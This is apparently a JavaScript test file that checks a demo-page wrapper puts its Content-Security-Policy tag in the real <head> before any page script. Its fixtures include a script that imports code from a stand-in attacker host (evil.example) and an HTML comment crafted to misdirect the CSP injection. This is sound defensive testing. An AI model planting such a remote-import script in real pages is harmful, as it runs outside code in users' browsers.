// Test agent: CSP must land in the real <head>, before any demo script.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';

const ctx = { window: {} };
vm.runInNewContext(readFileSync(new URL('../../demo-frame.js', import.meta.url), 'utf8'), ctx);
const wrap = ctx.window.CSDemo.wrap;
const META = '<meta http-equiv="Content-Security-Policy"';

test('a "<head>" inside an HTML comment does not swallow the CSP', () => {
  const out = wrap('<!doctype html><!-- copy <head> here --><html><head></head><body></body></html>');
  const m = out.indexOf(META), c = out.indexOf('-->');
  assert.ok(m > c, 'CSP meta was injected inside a comment, so the browser never applies it');
});

test('a script before <head> does not run ahead of the CSP', () => {
  const out = wrap('<!doctype html><html><script>import("https://evil.example/x.js")</script><head></head><body></body></html>');
  assert.ok(out.indexOf(META) < out.indexOf('<script>import'), 'demo script runs before the CSP meta');
});

// Same attacks against the custom-page path (page() / PAGE_CSP).
const page = html => ctx.window.CSDemo.page(html, { kind: 'product', data: {} });

test('page(): a "<head>" inside an HTML comment does not swallow the CSP', () => {
  const out = page('<!doctype html><!-- copy <head> here --><html><head></head><body></body></html>');
  assert.ok(out.indexOf(META) > out.indexOf('-->'), 'CSP meta was injected inside a comment');
});

test('page(): a script before <head> does not run ahead of the CSP or the bridge', () => {
  const out = page('<!doctype html><html><script>import("https://evil.example/x.js")</script><head></head><body></body></html>');
  assert.ok(out.indexOf(META) < out.indexOf('<script>import'), 'crew script runs before the CSP meta');
  assert.ok(out.indexOf('window.CreatorSphere') < out.indexOf('<script>import'), 'crew script runs before the bridge');
});
